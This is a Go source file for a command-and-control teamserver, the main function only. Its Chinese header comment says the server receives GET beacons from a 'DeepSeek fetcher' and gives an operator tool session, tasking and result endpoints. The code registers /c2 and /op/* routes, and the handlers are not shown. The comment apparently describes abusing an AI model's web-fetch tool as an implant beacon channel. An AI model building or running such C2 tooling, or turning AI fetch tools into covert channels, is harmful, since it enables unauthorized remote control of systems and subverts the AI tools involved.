// teamserver: C2 服务端
//
// 负责监听公网 HTTP、接收 DeepSeek 抓取器的 GET beacon、维护持久化 session/任务/结果，
// 并给操作端 tsctl 提供 /op/* 管理接口。
package main

import (
	"flag"
	"fmt"
	"log"
	"net/http"
	"sync"
	"time"
)

type Server struct {
	StateDir     string
	TaskTimeout  time.Duration
	OnlineWindow time.Duration
	mu           sync.Mutex
}

func main() {
	var (
		port         = flag.Int("port", 8899, "监听端口")
		stateDir     = flag.String("state", "./state", "持久化状态目录")
		taskTimeout  = flag.Float64("timeout", 300, "delivered 任务多久无结果后重投(秒)")
		onlineWindow = flag.Float64("online-window", 30, "无心跳多少秒后视为离线(秒)")
	)
	flag.Parse()

	s := &Server{
		StateDir:     *stateDir,
		TaskTimeout:  time.Duration(*taskTimeout * float64(time.Second)),
		OnlineWindow: time.Duration(*onlineWindow * float64(time.Second)),
	}
	if err := s.ensureState(); err != nil {
		log.Fatalf("init state: %v", err)
	}

	mux := http.NewServeMux()
	mux.HandleFunc("/c2", s.handleC2)
	mux.HandleFunc("/op/sessions", s.handleOpSessions)
	mux.HandleFunc("/op/add", s.handleOpAdd)
	mux.HandleFunc("/op/tasks", s.handleOpTasks)
	mux.HandleFunc("/op/results", s.handleOpResults)
	mux.HandleFunc("/op/beacons", s.handleOpBeacons)
	mux.HandleFunc("/", func(w http.ResponseWriter, r *http.Request) {
		if r.URL.Path != "/" {
			http.Error(w, "not found", http.StatusNotFound)
			return
		}
		writeBytes(w, http.StatusOK, []byte("c2-teamserver v2-go ok"))
	})

	addr := fmt.Sprintf("127.0.0.1:%d", *port)
	log.Printf("[*] teamserver on %s state=%s", addr, s.StateDir)
	if err := http.ListenAndServe(addr, mux); err != nil {
		log.Fatal(err)
	}
}
